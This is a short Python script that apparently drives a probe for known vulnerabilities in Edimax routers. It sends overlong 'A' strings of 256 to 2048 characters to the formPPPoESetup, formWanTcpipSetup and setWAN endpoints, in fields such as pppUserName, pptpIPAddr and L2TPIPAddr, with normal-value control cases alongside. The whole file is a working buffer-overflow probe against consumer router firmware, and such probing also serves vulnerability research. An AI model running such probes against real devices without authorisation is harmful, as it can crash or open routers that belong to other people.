import sys
sys.path.insert(0, '/tmp')
import edimax_known_cve_probe2 as p
p.OUT = '/tmp/edimax-ppp-setwan-probe.json'
cases = []
for n in (256, 512, 1024, 2048):
    cases.append({'name':f'formPPPoESetup_pppUserName_{n}','path':'/goform/formPPPoESetup','body':f'pppUserName={"A"*n}&pppMTU=','markers':[]})
cases.append({'name':'formPPPoESetup_pppUserName_normal_control','path':'/goform/formPPPoESetup','body':'pppUserName=user1&pppMTU=','markers':[]})
for n in (256, 512, 1024, 2048):
    cases.append({'name':f'formWanTcpipSetup_ipMode_ppp_pppUserName_{n}','path':'/goform/formWanTcpipSetup','body':f'ipMode=ppp&pppUserName={"A"*n}','markers':[]})
cases.append({'name':'formWanTcpipSetup_ipMode_ppp_normal_control','path':'/goform/formWanTcpipSetup','body':'ipMode=ppp&pppUserName=user1','markers':[]})
for n in (256, 512, 1024):
    cases.append({'name':f'setWAN_wanMode3_pptpIpMode1_pptpIPAddr_{n}','path':'/goform/setWAN','body':f'wanMode=3&pptpIpMode=1&pptpIPAddr={"A"*n}','markers':[]})
cases.append({'name':'setWAN_wanMode3_pptpIpMode1_pptpIPAddr_normal_control','path':'/goform/setWAN','body':'wanMode=3&pptpIpMode=1&pptpIPAddr=10.0.0.1','markers':[]})
for n in (256, 512):
    cases.append({'name':f'setWAN_wanMode6_L2TPIpMode1_L2TPIPAddr_{n}','path':'/goform/setWAN','body':f'wanMode=6&L2TPIpMode=1&L2TPIPAddr={"A"*n}','markers':[]})
p.CASES = cases
p.main()
